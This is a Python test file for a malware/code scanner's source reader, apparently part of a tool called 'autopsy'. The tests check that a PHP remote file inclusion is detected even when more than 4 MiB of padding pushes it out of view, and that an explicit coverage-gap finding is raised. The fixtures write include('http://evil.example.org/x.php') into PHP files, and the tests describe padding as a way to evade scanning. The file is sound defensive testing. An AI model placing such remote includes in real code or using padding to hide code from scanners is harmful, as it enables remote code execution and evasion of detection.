"""Read-coverage tests for the ``SourceCodeDeepReader`` (``autopsy.readers.source_code``).

Regression for bug 5: code-semantics used to read only a 4-MiB PREFIX, so a dispatcher/RFI/sink
pushed past the cap by padding evaded detection with no signal. The reader now scans head+tail and
emits an explicit ``coverage-gap`` Finding when the budget is hit.
"""

from __future__ import annotations

import asyncio
from pathlib import Path
from typing import Any

from autopsy.domain.model import IntakeReport, SourceInfo
from autopsy.readers.source_code import _MAX_READ, build_source_code_deep_reader


def _kb() -> IntakeReport:
    return IntakeReport(job_id="j", source=SourceInfo(key="local", filename="a.zip"))


def _read(target: str) -> list[Any]:
    return asyncio.run(build_source_code_deep_reader().deep_read_binary(target, _kb()))


def test_padding_cannot_hide_tail_code_and_gap_is_flagged(tmp_path: Path) -> None:
    """An RFI placed AFTER >4 MiB of comment padding lands in the tail — the prefix-only read
    missed it. Head+tail scanning surfaces it, and a coverage-gap Finding announces the elision."""
    pad = b"// pad\n" * ((_MAX_READ + 1024 * 1024) // 7)  # comfortably over the 4-MiB budget
    code = b"<?php\n" + pad + b"\ninclude('http://evil.example.org/x.php');\n"
    f = tmp_path / "big.php"
    f.write_bytes(code)
    assert f.stat().st_size > _MAX_READ

    out = _read(str(f))
    kinds = {x.kind for x in out}
    assert "remote-include" in kinds, "tail RFI must be seen despite leading padding"
    gap = [x for x in out if x.kind == "coverage-gap"]
    assert gap, "an over-budget source must emit an explicit truncated/partial-coverage finding"
    assert gap[0].detail["truncated"] is True
    assert gap[0].detail["original_bytes"] == f.stat().st_size


def test_small_source_has_no_coverage_gap(tmp_path: Path) -> None:
    """A within-budget member is scanned whole — no spurious coverage-gap Finding."""
    f = tmp_path / "small.php"
    f.write_bytes(b"<?php\ninclude('http://evil.example.org/x.php');\n")
    out = _read(str(f))
    assert any(x.kind == "remote-include" for x in out)
    assert not any(x.kind == "coverage-gap" for x in out)
